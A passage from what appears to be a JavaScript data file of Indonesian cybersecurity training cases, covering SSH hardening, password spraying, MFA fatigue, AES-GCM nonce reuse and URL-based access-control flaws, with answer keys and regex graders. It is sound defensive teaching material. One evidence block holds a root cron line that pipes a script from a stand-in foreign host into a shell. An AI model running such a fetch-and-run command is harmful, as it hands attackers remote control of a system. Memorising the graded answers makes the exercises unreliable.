      "Audit pengerasan menemukan PermitRootLogin yes dan PasswordAuthentication yes di SSH, akun magang dengan sudo tanpa password untuk semua perintah, berkas SUID root buatan sendiri yang bisa membuka berkas apa pun, dan cron root yang mengunduh skrip dari alamat asing setiap 5 menit.",
      "Server melayani aplikasi layanan publik dan menyimpan data warga.",
    ],
    masalah:
      "Beberapa jalur eskalasi dan persistensi terbuka sekaligus. Kamu harus memprioritaskan dan mengeraskan tanpa memutus layanan.",
    bukti: [
      {
        judul: "Temuan audit",
        isi: `sshd_config: PermitRootLogin yes, PasswordAuthentication yes
sudoers: magang ALL=(ALL) NOPASSWD: ALL
find SUID: /usr/bin/editor-custom (SUID root, bisa membuka file apa pun)
crontab root: */5 * * * * curl http://alamat-asing/x.sh | sh`,
      },
      {
        judul: "Konteks layanan",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Data", "Data warga, sensitif"],
            ["Akses admin sah", "Dua admin dengan kunci SSH pribadi"],
            ["Jendela pemeliharaan", "Malam hari, 2 jam"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Temuan paling berbahaya",
        soal: "Temuan mana yang menandakan kemungkinan kompromi aktif, bukan sekadar konfigurasi lemah?",
        opsi: [
          {
            teks: "Cron root yang mengunduh dan menjalankan skrip dari alamat asing setiap 5 menit: itu pola persistensi penyerang, bukan administrasi normal.",
            benar: true,
            bahas: "curl | sh dari alamat asing sebagai root adalah kendali jarak jauh terjadwal. Ini harus diperlakukan sebagai insiden, bukan sekadar temuan pengerasan.",
          },
          {
            teks: "PermitRootLogin yes, karena root adalah akun terkuat.",
            bahas: "Berbahaya, tetapi itu konfigurasi lemah. Cron asing menunjukkan pihak lain mungkin sudah di dalam.",
          },
          {
            teks: "Akun magang dengan sudo bebas.",
            bahas: "Pelanggaran least privilege serius, tetapi belum tentu kompromi aktif seperti cron asing.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan penanganan",
        soal: "Urutkan langkah penanganan temuan-temuan ini.",
        langkah: [
          "Isolasi server dan jaga bukti; nonaktifkan cron asing tanpa menghapus jejaknya dari catatan",
          "Investigasi jalur masuk dan apakah data warga diakses",
          "Bangun ulang atau bersihkan terverifikasi, rotasi semua kredensial dan kunci",
          "Pengerasan: SSH kunci saja tanpa root login, sudo terbatas per perintah, hapus SUID tidak sah, auditd dan pemantauan cron",
        ],
        bahas: "Persistensi aktif mengubah audit menjadi insiden. Bukti dan dampak dulu, pemulihan bersih, baru pengerasan menyeluruh agar jalur yang sama tertutup.",
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Konfigurasi SSH yang dikeraskan",
        soal: "Tulis baris sshd_config yang benar: larang login root langsung, matikan autentikasi password, dan batasi percobaan autentikasi menjadi 3.",
        lang: "Konfigurasi",
        starter: `PermitRootLogin yes
PasswordAuthentication yes`,
        checks: [
          { label: "PermitRootLogin no atau prohibit-password", pattern: "PermitRootLogin\\s+(no|prohibit-password)" },
          { label: "PasswordAuthentication no", pattern: "PasswordAuthentication\\s+no" },
          { label: "MaxAuthTries 3", pattern: "MaxAuthTries\\s+3" },
        ],
        hint: "PermitRootLogin no, PasswordAuthentication no, MaxAuthTries 3. Pastikan kunci admin sudah terpasang dan teruji sebelum menerapkan.",
        solusi: `PermitRootLogin no
PasswordAuthentication no
MaxAuthTries 3`,
        bahas: "Admin masuk sebagai pengguna pribadi dengan kunci, lalu sudo terbatas. Root langsung dan password dari jaringan tertutup.",
      },
    ],
    pembahasan: {
      akar: "Pengerasan dasar tidak pernah dilakukan dan persistensi asing sudah tertanam: SSH longgar, sudo tanpa batas, SUID berbahaya, cron unduhan skrip.",
      langkah: [
        "Perlakukan cron asing sebagai insiden: isolasi, bukti, investigasi dampak data warga.",
        "Pemulihan bersih dan rotasi kredensial/kunci menyeluruh.",
        "SSH kunci saja, tanpa root login, sumber terbatas, MaxAuthTries kecil.",
        "Sudo per perintah sesuai tugas, hapus SUID tidak sah, audit berkala SUID/cron/sudoers.",
        "auditd, log terpusat, alert perubahan cron dan sudoers, pembaruan keamanan terjadwal.",
      ],
      hasil:
        "Server fiktif kembali melayani setelah pemulihan, jalur persistensi tertutup, dan perubahan cron berikutnya memicu alert seketika.",
      pelajaran: [
        "Temuan audit bisa berarti insiden aktif; bedakan konfigurasi lemah dari persistensi penyerang.",
        "Sudo bebas dan SUID buatan sendiri menghapus batas antara pengguna biasa dan root.",
        "Pengerasan harus diuji agar tidak mengunci admin sah di luar.",
      ],
    },
  },

  8: {
    judul: "Akun layanan lama masuk Domain Admins jam 02.15",
    org: "Perusahaan manufaktur fiktif di Karawang, Active Directory",
    latar: [
      "Log domain controller menunjukkan rentetan gagal login dari IP asing ke beberapa akun, lalu berhasil pada akun layanan lama svc-lama yang kata sandinya tidak diganti bertahun-tahun. Dua menit kemudian akun itu ditambahkan ke grup Domain Admins.",
      "Akun layanan itu seharusnya hanya menjalankan satu aplikasi lama dan tidak pernah login interaktif.",
    ],
    masalah:
      "Pola password spraying yang berhasil dan eskalasi hak istimewa. Kamu harus membaca event Windows dan merespons sebagai insiden identitas.",
    bukti: [
      {
        judul: "Event log domain controller",
        isi: `02:10 Event 4625 gagal login akun=admin sumber=103.10.4.8
02:11 Event 4625 gagal login akun=backup sumber=103.10.4.8
02:12 Event 4625 gagal login akun=svc-lama sumber=103.10.4.8
02:13 Event 4624 BERHASIL login akun=svc-lama sumber=103.10.4.8
02:15 Akun svc-lama ditambahkan ke grup Domain Admins`,
      },
      {
        judul: "Kondisi akun",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["svc-lama", "Kata sandi sama sejak 2019, tanpa MFA, boleh login jarak jauh"],
            ["Grup Domain Admins", "Berisi 9 akun, termasuk akun layanan"],
            ["Alert perubahan grup istimewa", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Membaca pola serangan",
        soal: "Pola 4625 beruntun ke banyak akun lalu 4624 berhasil menunjukkan apa?",
        opsi: [
          {
            teks: "Password spraying: sedikit kata sandi umum dicoba ke banyak akun untuk menghindari lockout, dan satu akun lemah berhasil ditembus.",
            benar: true,
            bahas: "4625 adalah gagal login, 4624 berhasil. Menyebar percobaan ke banyak akun menghindari penguncian per akun; akun layanan lama berkata sandi lemah adalah titik masuknya.",
          },
          {
            teks: "Pengguna sah lupa kata sandi berulang kali.",
            bahas: "Sumber IP asing, banyak akun berbeda, dan jam 02.10 bukan pola lupa kata sandi karyawan.",
          },
          {
            teks: "Domain controller sedang sinkronisasi replikasi.",
            bahas: "Replikasi tidak menghasilkan gagal login dari IP asing.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan respons insiden identitas",
        soal: "Urutkan langkah respons terhadap akun yang diambil alih dan dinaikkan haknya ini.",
        langkah: [
          "Nonaktifkan svc-lama, keluarkan dari Domain Admins, dan cabut sesi/tiket aktifnya",
          "Periksa log untuk akun lain yang disentuh, perubahan grup, dan akses data sejak 02.13",
          "Rotasi kata sandi akun istimewa dan layanan, termasuk pertimbangan reset krbtgt dua kali bila indikasi kompromi domain luas",
          "Kurangi anggota Domain Admins, terapkan tiering, LAPS, MFA akses jarak jauh, dan alert perubahan grup istimewa",
        ],
        bahas: "Hentikan akun yang dikuasai penyerang dulu, lalu tentukan luas dampak. Perbaikan struktural (tiering, LAPS, MFA, alert) mencegah pengulangan lewat akun lemah berikutnya.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Akun layanan yang benar",
        soal: "Pengelolaan akun layanan yang benar untuk aplikasi lama ini?",
        opsi: [
          {
            teks: "Kata sandi panjang acak yang dirotasi otomatis (gMSA bila memungkinkan), hak seminimal mungkin, dilarang login interaktif/jarak jauh, dan dipantau penggunaannya.",
            benar: true,
            bahas: "Akun layanan adalah kredensial mesin: kuat, terrotasi, terbatas hak dan jenis logon-nya. Ia tidak boleh menjadi jalan pintas ke Domain Admins.",
          },
          {
            teks: "Samakan kata sandinya dengan akun admin agar mudah diingat tim.",
            bahas: "Berbagi kredensial istimewa memperluas dampak satu kebocoran ke semuanya.",
          },
          {
            teks: "Masukkan ke Domain Admins agar aplikasi tidak error izin.",
            bahas: "Hak berlebih permanen untuk menghindari diagnosis izin adalah penyebab insiden seperti ini.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Akun layanan lama berkata sandi lemah dan tidak terrotasi, boleh login jarak jauh tanpa MFA, dan perubahan grup istimewa tidak dipantau.",
      langkah: [
        "Nonaktifkan akun, cabut hak dan sesi, investigasi dampak menyeluruh.",
        "Inventaris akun istimewa dan layanan; rotasi, gMSA, larangan logon interaktif untuk akun layanan.",
        "Tiering admin, LAPS untuk kata sandi admin lokal, MFA untuk akses jarak jauh/VPN.",
        "Alert real-time perubahan Domain Admins dan login asing ke akun istimewa.",
        "Kebijakan kata sandi dan perlindungan spraying: smart lockout, daftar kata sandi terlarang.",
      ],
      hasil:
        "Akun fiktif yang dikuasai penyerang dinonaktifkan pagi itu juga, tidak ditemukan persistensi lain, dan perubahan grup istimewa berikutnya memicu alert seketika.",
      pelajaran: [
        "Event 4625/4624 yang dibaca berurutan menceritakan serangan yang sedang berjalan.",
        "Akun layanan lama adalah pintu belakang yang sering dilupakan inventaris.",
        "Perubahan grup istimewa harus selalu berisik: alert, bukan catatan diam.",
      ],
    },
  },

  9: {
    judul: "Aplikasi kasir berjalan sebagai admin di semua komputer",
    org: "Ritel minimarket fiktif di Yogyakarta, 12 gerai",
    latar: [
      "Aplikasi kasir lama hanya mau berjalan bila pengguna Windows adalah administrator, jadi semua kasir login sebagai admin lokal. Satu komputer kasir terinfeksi malware dari lampiran email dan malware langsung punya hak penuh, menyebar ke share gerai lain. Patch Windows juga ditunda karena takut aplikasi kasir rusak.",
      "Disk tidak terenkripsi dan boot dari USB tidak dimatikan di komputer gerai.",
    ],
    masalah:
      "Hak istimewa berlebih dan patching yang ditakuti mengubah satu infeksi menjadi insiden semua gerai. Kamu harus menata pengerasan OS secara realistis.",
    bukti: [
      {
        judul: "Kondisi komputer gerai",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Akun kasir", "Administrator lokal di semua komputer"],
            ["Patch Windows", "Ditunda 8 bulan"],
            ["Enkripsi disk", "Tidak ada"],
            ["Share antar-gerai", "Bisa ditulis semua komputer kasir"],
          ],
        },
      },
      {
        judul: "Kejadian infeksi",
        isi: `Kasir membuka lampiran "invoice.exe" dari email.
Malware berjalan dengan hak admin, mematikan antivirus,
lalu menyalin dirinya ke share semua gerai.`,
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Kenapa hak admin memperparah infeksi",
        soal: "Apa peran akun administrator dalam penyebaran malware ini?",
        opsi: [
          {
            teks: "Malware mewarisi hak pengguna yang menjalankannya; sebagai admin ia bisa mematikan pertahanan, memasang persistensi sistem, dan menulis ke mana pun termasuk share.",
            benar: true,
            bahas: "Privilege separation membatasi kerusakan: pengguna standar yang terinfeksi tidak bisa mengubah sistem. Hak admin harian menghapus batas itu.",
          },
          {
            teks: "Admin membuat email lebih mudah masuk.",
            bahas: "Email masuk lewat jalur lain; hak admin menentukan seberapa dalam malware bisa berakar.",
          },
          {
            teks: "Antivirus hanya bekerja untuk akun standar.",
            bahas: "Antivirus bekerja untuk semua akun, tetapi admin bisa mematikannya.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan pengerasan gerai",
        soal: "Urutkan langkah pengerasan komputer gerai tanpa menghentikan penjualan.",
        langkah: [
          "Uji aplikasi kasir sebagai pengguna standar di satu gerai percontohan, perbaiki izin folder/registry yang benar-benar dibutuhkan",
          "Turunkan akun kasir menjadi standar, admin lokal unik per komputer dikelola terpusat (LAPS)",
          "Aktifkan patch terjadwal dengan uji percontohan, enkripsi disk, dan Secure Boot",
          "Batasi share antar-gerai seminimal mungkin dan pasang EDR dengan alert terpusat",
        ],
        bahas: "Percontohan membuktikan aplikasi bisa jalan tanpa admin sebelum diterapkan luas. Patch, enkripsi, dan segmentasi share menutup jalur penyebaran berikutnya.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Patch yang ditakuti",
        soal: "Cara benar menghadapi ketakutan patch merusak aplikasi kasir?",
        opsi: [
          {
            teks: "Ring percontohan: patch satu gerai dulu, pantau, lalu sebarkan bertahap dengan jadwal dan rencana rollback; jangan menunda tanpa batas.",
            benar: true,
            bahas: "Risiko patch dikelola dengan penyebaran bertahap dan pengujian, bukan penghindaran permanen yang membiarkan celah dikenal terbuka.",
          },
          {
            teks: "Jangan patch selama aplikasi lama masih dipakai.",
            bahas: "Celah yang sudah ada patch-nya adalah target termudah penyerang.",
          },
          {
            teks: "Patch semua gerai serentak tengah malam tanpa uji.",
            bahas: "Bila rusak, semua gerai berhenti bersamaan. Bertahap adalah kuncinya.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Aplikasi lama memaksa hak admin harian, patch ditunda tanpa batas, dan share datar antar-gerai membuat satu infeksi menjadi insiden rantai.",
      langkah: [
        "Pengguna standar untuk kasir, izin aplikasi diperbaiki seperlunya, LAPS untuk admin lokal.",
        "Patch bertahap dengan ring percontohan dan rollback.",
        "Enkripsi disk, Secure Boot, matikan boot USB, kontrol aplikasi/lampiran email.",
        "Segmentasi jaringan gerai dan share seminimal mungkin.",
        "EDR dan alert terpusat, backup konfigurasi kasir teruji.",
      ],
      hasil:
        "Infeksi lampiran berikutnya fiktif berhenti di satu komputer tanpa hak mematikan pertahanan, dan patch berjalan rutin tanpa mengganggu penjualan.",
      pelajaran: [
        "Hak istimewa harian adalah pengali dampak setiap infeksi.",
        "Kompatibilitas aplikasi diselesaikan dengan izin seperlunya, bukan admin untuk semua.",
        "Patch bertahap mengelola risiko perubahan dan risiko celah sekaligus.",
      ],
    },
  },

  10: {
    judul: "Password di-hash SHA-256, backup terenkripsi kuncinya di sebelahnya",
    org: "Startup jasa fiktif di Jakarta, audit kriptografi dasar",
    latar: [
      "Audit menemukan password pengguna disimpan sebagai hash SHA-256 tanpa salt, backup terenkripsi AES-256 tetapi kuncinya disimpan di server yang sama dalam file teks, dan token reset password dibuat dari timestamp. Tim merasa sudah aman karena memakai nama algoritma yang kuat.",
      "Sebuah file unduhan juga hash-nya berbeda dari hash resmi penerbit, tetapi tetap dipasang karena dianggap kesalahan salin.",
    ],
    masalah:
      "Algoritma kuat dipakai dengan cara yang salah. Kamu harus membedakan hash, enkripsi, dan pengelolaan kunci yang benar.",
    bukti: [
      {
        judul: "Temuan audit kriptografi",
        isi: `Database: password = SHA256(password) tanpa salt
Backup: AES-256, kunci di /srv/backup/kunci.txt (server sama)
Token reset: md5(timestamp_detik)
Unduhan installer: hash berbeda dari situs resmi, tetap dipasang`,
      },
      {
        judul: "Konteks",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Pengguna terdaftar", "±40.000"],
            ["Password lemah umum", "Banyak, tanpa kebijakan"],
            ["Akses server backup", "Sama dengan akses server aplikasi"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · SHA-256 untuk password",
        soal: "Kenapa SHA-256 tanpa salt tidak layak menyimpan password?",
        opsi: [
          {
            teks: "SHA-256 dirancang cepat; penyerang bisa menebak miliaran password per detik, dan tanpa salt password sama menghasilkan hash sama sehingga tabel pelangi dan korelasi antar-pengguna mudah.",
            benar: true,
            bahas: "Password butuh fungsi hash lambat dan adaptif dengan salt unik per pengguna: Argon2id atau bcrypt. Kecepatan adalah musuh dalam penyimpanan password.",
          },
          {
            teks: "SHA-256 sudah bisa dibalik dengan mudah oleh siapa pun.",
            bahas: "Hash tidak dibalik; yang dilakukan penyerang adalah menebak dan membandingkan, dan kecepatan SHA-256 membuatnya murah.",
          },
          {
            teks: "Salt membuat password terenkripsi dua kali.",
            bahas: "Salt bukan enkripsi; ia nilai acak unik yang membuat hash tiap pengguna berbeda dan menggagalkan tabel prahitung.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Kunci di server yang sama",
        soal: "Apa masalah backup AES-256 dengan kunci di server yang sama?",
        opsi: [
          {
            teks: "Siapa pun yang menguasai server mendapat data terenkripsi dan kuncinya sekaligus; enkripsi tidak memberi perlindungan dari kompromi server itu.",
            benar: true,
            bahas: "Enkripsi hanya sekuat pengelolaan kuncinya. Kunci harus terpisah: KMS/HSM atau minimal sistem dan kredensial berbeda dengan akses terbatas dan audit.",
          },
          {
            teks: "AES-256 terlalu lambat untuk backup.",
            bahas: "AES modern cepat dengan akselerasi perangkat keras; masalahnya lokasi kunci.",
          },
          {
            teks: "Backup tidak boleh dienkripsi karena menyulitkan restore.",
            bahas: "Backup justru wajib terenkripsi, dengan kunci terpisah dan restore teruji.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Token reset dari timestamp",
        soal: "Kenapa token reset md5(timestamp) berbahaya dan penggantinya?",
        opsi: [
          {
            teks: "Timestamp bisa ditebak dalam jendela sempit sehingga token bisa dibuat penyerang; gunakan token acak kriptografis panjang, sekali pakai, kedaluwarsa singkat, tersimpan ter-hash.",
            benar: true,
            bahas: "Token keamanan butuh entropi dari CSPRNG, bukan waktu. Sekali pakai dan kedaluwarsa membatasi jendela penyalahgunaan.",
          },
          {
            teks: "MD5 menghasilkan token terlalu pendek untuk email.",
            bahas: "Panjang bukan masalah utamanya; ketertebakan sumbernya yang fatal.",
          },
          {
            teks: "Timestamp berubah setiap detik sehingga token selalu unik dan aman.",
            bahas: "Unik tidak sama dengan tidak tertebak. Penyerang tinggal mencoba detik-detik di sekitar permintaan reset.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Nama algoritma kuat dipakai tanpa sifat yang dibutuhkan: hash cepat tanpa salt untuk password, kunci enkripsi bersama data, token dari sumber tertebak, dan verifikasi integritas diabaikan.",
      langkah: [
        "Migrasi password ke Argon2id/bcrypt dengan salt unik; paksa reset bertahap saat login berikutnya.",
        "Kunci backup dipindah ke KMS atau sistem terpisah, akses terbatas, rotasi, uji restore.",
        "Token reset acak CSPRNG, sekali pakai, kedaluwarsa 30 menit, tersimpan ter-hash.",
        "Verifikasi hash/signature unduhan sebelum pasang; hash berbeda berarti berhenti dan investigasi.",
        "Kebijakan password dan pemeriksaan password bocor saat pendaftaran.",
      ],
      hasil:
        "Audit ulang fiktif menutup temuan kriptografi; kebocoran database berikutnya tidak lagi berarti password mudah ditebak massal.",
      pelajaran: [
        "Pilih primitif dari sifat yang dibutuhkan: lambat untuk password, acak untuk token, terpisah untuk kunci.",
        "Enkripsi tanpa pengelolaan kunci adalah teater keamanan.",
        "Hash berbeda pada unduhan adalah sinyal berhenti, bukan kesalahan salin.",
      ],
    },
  },

  11: {
    judul: "Nonce AES-GCM yang sama dipakai ulang ribuan kali",
    org: "Aplikasi arsip dokumen fiktif di Depok",
    latar: [
      "Dokumen klien dienkripsi AES-GCM dengan kunci yang sama dan nonce tetap yang ditulis di kode. Pengembang memilih nonce tetap agar dekripsi mudah. Audit menunjukkan ribuan dokumen memakai pasangan kunci dan nonce yang sama persis.",
      "Kunci enkripsi juga sama di lingkungan pengembangan dan produksi, dan tersimpan di repo bersama kode.",
    ],
    masalah:
      "Pemakaian ulang nonce pada AES-GCM meruntuhkan kerahasiaan dan autentikasi. Kamu harus memahami dampaknya dan merancang enkripsi yang benar.",
    bukti: [
      {
        judul: "Kode enkripsi dokumen",
        isi: `const kunci = Buffer.from(process.env.KUNCI_ARSIP, "hex") // sama di semua lingkungan
const nonce = Buffer.alloc(12, 7) // tetap, untuk semua dokumen
const cipher = createCipheriv("aes-256-gcm", kunci, nonce)`,
      },
      {
        judul: "Skala pemakaian",
        tabel: {
          kolom: ["Hal", "Nilai"],
          baris: [
            ["Dokumen terenkripsi pasangan kunci+nonce sama", "±18.000"],
            ["Kunci di repo", "Ya, riwayat commit lama"],
            ["Rotasi kunci", "Tidak pernah"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Dampak nonce dipakai ulang",
        soal: "Kenapa nonce yang sama dengan kunci yang sama pada AES-GCM sangat berbahaya?",
        opsi: [
          {
            teks: "Keystream yang sama dipakai ulang sehingga XOR dua ciphertext membocorkan XOR plaintext-nya, dan kunci autentikasi GHASH bisa dipulihkan untuk memalsukan tag.",
            benar: true,
            bahas: "GCM adalah mode counter: nonce unik per pesan dengan kunci yang sama adalah syarat mutlak. Pemakaian ulang merusak kerahasiaan dan integritas sekaligus.",
          },
          {
            teks: "Nonce tetap hanya membuat enkripsi sedikit lebih lambat.",
            bahas: "Dampaknya kriptografis fatal, bukan performa.",
          },
          {
            teks: "Nonce harus rahasia, jadi nonce tetap yang diketahui semua orang adalah masalahnya.",
            bahas: "Nonce tidak harus rahasia; ia harus unik. Nonce acak yang disimpan bersama ciphertext adalah pola normal.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan pemulihan enkripsi arsip",
        soal: "Urutkan langkah memulihkan arsip dokumen ini.",
        langkah: [
          "Hentikan enkripsi baru dengan nonce tetap; anggap dokumen lama berpotensi terbaca pihak yang punya ciphertext",
          "Buat kunci baru di KMS terpisah per lingkungan, keluarkan kunci lama dari repo dan rotasi",
          "Enkripsi ulang dokumen dengan nonce acak unik per dokumen (atau kunci data per dokumen/envelope encryption)",
          "Verifikasi dekripsi dan integritas hasil enkripsi ulang, lalu musnahkan kunci lama sesuai kebijakan",
        ],
        bahas: "Menghentikan kerusakan baru, memisahkan kunci dari kode, enkripsi ulang dengan nonce unik, dan verifikasi. Envelope encryption membuat rotasi berikutnya jauh lebih mudah.",
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Enkripsi dengan nonce acak unik",
        soal: "Tulis potongan Node.js: buat nonce acak 12 byte dengan randomBytes, enkripsi aes-256-gcm, dan kembalikan nonce, tag autentikasi, dan ciphertext.",
        lang: "JavaScript",
        starter: `const nonce = Buffer.alloc(12, 7)
const cipher = createCipheriv("aes-256-gcm", kunci, nonce)
const ciphertext = Buffer.concat([cipher.update(plaintext), cipher.final()])`,
        checks: [
          { label: "Nonce acak randomBytes(12)", pattern: "randomBytes\\(\\s*12\\s*\\)" },
          { label: "createCipheriv aes-256-gcm dengan nonce itu", pattern: "createCipheriv\\(\\s*[\"']aes-256-gcm[\"']\\s*,\\s*kunci\\s*,\\s*nonce\\s*\\)" },
          { label: "Mengambil tag autentikasi getAuthTag", pattern: "getAuthTag\\(\\)" },
          { label: "Tidak ada nonce tetap Buffer.alloc", pattern: "^(?![\\s\\S]*Buffer\\.alloc)[\\s\\S]*$" },
        ],
        hint: "const nonce = randomBytes(12); ... const tag = cipher.getAuthTag(); simpan nonce dan tag bersama ciphertext.",
        solusi: `const nonce = randomBytes(12)
const cipher = createCipheriv("aes-256-gcm", kunci, nonce)
const ciphertext = Buffer.concat([cipher.update(plaintext), cipher.final()])
const tag = cipher.getAuthTag()
// simpan nonce dan tag bersama ciphertext; keduanya bukan rahasia`,
        bahas: "Setiap dokumen kini punya nonce unik acak. Dekripsi memakai nonce dan tag tersimpan, dan tag memverifikasi integritas sebelum plaintext dipercaya.",
      },
    ],
    pembahasan: {
      akar: "Nonce tetap dengan kunci yang sama dipakai ribuan kali, kunci tersimpan di repo dan sama antar-lingkungan, tanpa rotasi.",
      langkah: [
        "Nonce acak unik per enkripsi; simpan nonce dan tag bersama ciphertext.",
        "Envelope encryption: kunci data per dokumen dibungkus kunci utama di KMS.",
        "Kunci terpisah per lingkungan, tidak di repo, rotasi terjadwal dan saat personel berubah.",
        "Enkripsi ulang arsip lama dan nilai kewajiban pemberitahuan klien.",
        "Gunakan pustaka kriptografi teruji; jangan merancang mode sendiri.",
      ],
      hasil:
        "Arsip fiktif terenkripsi ulang dengan nonce unik dan kunci KMS; audit berikutnya tidak menemukan pemakaian ulang nonce.",
      pelajaran: [
        "Pada GCM, keunikan nonce sama pentingnya dengan kerahasiaan kunci.",
        "Kunci di repo adalah kunci yang sudah dibagikan.",
        "Envelope encryption membuat rotasi dan pemisahan lingkungan praktis.",
      ],
    },
  },

  12: {
    judul: "MFA fatigue: persetujuan login jam 3 pagi dari negara lain",
    org: "Perusahaan jasa keuangan fiktif di Jakarta",
    latar: [
      "Seorang manajer menerima belasan notifikasi persetujuan MFA di ponselnya jam 3 pagi dan akhirnya menekan Setuju agar berhenti. Login berhasil dari negara lain, lalu aturan penerusan email dibuat diam-diam. Kata sandi manajer diduga bocor dari layanan lain yang memakai kata sandi sama.",
      "MFA yang dipakai adalah push approve sederhana tanpa konteks lokasi dan tanpa pencocokan angka.",
    ],
    masalah:
      "Faktor kedua bisa dikalahkan kelelahan dan rekayasa sosial. Kamu harus memilih MFA tahan phishing dan respons insidennya.",
    bukti: [
      {
        judul: "Log autentikasi",
        isi: `02.58 login password benar, IP negara asing, MFA push dikirim
02.58-03.07 MFA push ditolak/diabaikan 14 kali
03.08 MFA push DISETUJUI dari ponsel manajer
03.11 aturan penerusan email dibuat ke alamat eksternal`,
      },
      {
        judul: "Kondisi autentikasi",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["MFA", "Push approve tanpa konteks/angka"],
            ["Kata sandi", "Dipakai ulang di layanan lain yang pernah bocor"],
            ["Alert impossible travel", "Tidak ada"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "urut",
        judul: "Tahap 1 · Urutan respons pengambilalihan akun",
        soal: "Urutkan langkah respons terhadap akun manajer yang diambil alih ini.",
        langkah: [
          "Cabut semua sesi dan token akun, paksa ganti kata sandi, nonaktifkan aturan penerusan email",
          "Periksa log: email yang diteruskan, data diakses, perubahan lain sejak login asing",
          "Daftarkan ulang MFA tahan phishing (passkey/FIDO2) dan periksa perangkat terdaftar",
          "Pasang alert impossible travel dan MFA fatigue, latih staf melaporkan push tak dikenal",
        ],
        bahas: "Memutus akses penyerang dan jalur persistensi (aturan penerusan) dulu, lalu dampak, lalu faktor autentikasi yang tidak bisa dipancing persetujuannya.",
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Kenapa push approve lemah",
        soal: "Kelemahan utama push approve sederhana dalam kejadian ini?",
        opsi: [
          {
            teks: "Persetujuan tidak terikat pada konteks login; pengguna lelah bisa menyetujui sesi penyerang, dan tidak ada bukti pengguna sedang login di perangkat itu.",
            benar: true,
            bahas: "Number matching dan konteks lokasi membantu, tetapi passkey/FIDO2 mengikat autentikasi pada origin dan perangkat secara kriptografis sehingga tidak bisa dipancing dari jauh.",
          },
          {
            teks: "Notifikasi push tiba terlalu lambat.",
            bahas: "Kecepatan bukan masalahnya; persetujuan tanpa konteks yang bisa dimanipulasi.",
          },
          {
            teks: "Ponsel manajer seharusnya dimatikan malam hari.",
            bahas: "Kebijakan seperti itu tidak menyelesaikan desain MFA yang bisa dipancing.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Kata sandi dipakai ulang",
        soal: "Lapisan apa yang mengurangi dampak kata sandi bocor dari layanan lain?",
        opsi: [
          {
            teks: "Password manager dengan kata sandi unik per layanan, pemeriksaan kata sandi bocor saat login/ganti, dan passkey yang menghilangkan kata sandi bersama.",
            benar: true,
            bahas: "Keunikan kata sandi memutus credential stuffing antar-layanan. Passkey melangkah lebih jauh: tidak ada rahasia bersama yang bisa bocor dan dipakai ulang.",
          },
          {
            teks: "Wajib ganti kata sandi tiap 30 hari dengan pola yang sama ditambah angka.",
            bahas: "Rotasi berkala tanpa kejadian bocor mendorong pola tertebak dan tidak menghentikan pemakaian ulang.",
          },
          {
            teks: "Kata sandi minimal 20 karakter yang sama di semua layanan penting.",
            bahas: "Panjang membantu, tetapi satu kebocoran tetap membuka semuanya bila dipakai ulang.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Kata sandi dipakai ulang dan bocor, MFA push tanpa konteks bisa dipancing sampai disetujui, dan tidak ada deteksi impossible travel atau aturan penerusan baru.",
      langkah: [
        "Cabut sesi, hapus aturan penerusan, ganti kata sandi, investigasi email terdampak.",
        "Passkey/FIDO2 untuk akun istimewa dan keuangan; number matching sebagai transisi.",
        "Password manager dan pemeriksaan kata sandi bocor.",
        "Alert impossible travel, MFA fatigue, dan pembuatan aturan penerusan eksternal.",
        "Pelatihan: push MFA tak dikenal adalah insiden, laporkan jangan setujui.",
      ],
      hasil:
        "Akun fiktif dipulihkan pagi itu juga, penerusan email dihentikan, dan percobaan serupa berikutnya tertahan passkey serta alert lokasi.",
      pelajaran: [
        "MFA yang bisa disetujui dalam keadaan lelah adalah MFA yang bisa dikalahkan penyerang sabar.",
        "Passkey mengikat autentikasi ke origin dan perangkat, tahan phishing secara desain.",
        "Aturan penerusan email adalah persistensi klasik yang wajib dipantau.",
      ],
    },
  },

  13: {
    judul: "Kasir bisa membuka laporan keuangan dengan mengganti angka di URL",
    org: "Ritel fiktif di Malang, aplikasi web internal",
    latar: [
      "Aplikasi internal memeriksa login, tetapi tidak memeriksa hak akses per halaman dan per data. Kasir yang mengganti /laporan/12 menjadi /laporan/13 melihat laporan cabang lain, dan membuka /admin/keuangan langsung menampilkan data keuangan perusahaan. Menu admin memang disembunyikan dari kasir, tetapi URL-nya bisa ditebak.",
      "API juga mengembalikan data cabang mana pun berdasarkan ID tanpa memeriksa cabang pengguna.",
    ],
    masalah:
      "Autentikasi ada, otorisasi tidak. Kamu harus menerapkan pemeriksaan hak di server untuk setiap objek dan fungsi.",
    bukti: [
      {
        judul: "Akses yang berhasil sebagai kasir",
        isi: `GET /laporan/13        -> 200 (laporan cabang lain)
GET /admin/keuangan    -> 200 (data keuangan perusahaan)
